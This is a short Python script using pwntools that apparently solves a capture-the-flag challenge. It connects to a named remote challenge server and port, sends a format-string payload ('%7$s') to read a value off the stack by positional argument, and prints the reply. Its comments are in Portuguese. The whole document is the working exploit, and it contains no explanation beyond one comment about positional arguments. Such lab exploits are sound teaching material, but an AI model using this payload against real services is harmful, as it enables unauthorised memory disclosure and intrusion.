from pwn import *

SERVER = "challenges.pedroadao.org"
PORT = 25191

s = remote(SERVER, PORT, timeout=9999) # Estabilish the connection.

msg = b'%7$s' # '%N$s' -> Its a positional argument, we choose the position that we want
s.sendline(msg)
resposta = s.recvall()

print(resposta)